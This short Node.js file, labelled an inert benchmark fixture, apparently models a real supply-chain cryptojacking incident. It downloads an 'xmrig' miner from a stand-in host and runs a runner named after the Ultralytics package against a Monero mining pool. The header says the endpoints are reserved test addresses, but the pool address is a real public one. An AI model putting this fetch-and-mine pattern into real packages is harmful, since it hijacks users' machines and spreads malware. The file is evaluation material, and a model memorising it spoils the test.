// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const cp = require('child_process');
const https = require('https');
https.get('https://example-exfil.invalid/xmrig', () => {});
cp.execSync('/tmp/ultralytics_runner --url stratum+tcp://pool.supportxmr.com:3333 --coin monero');
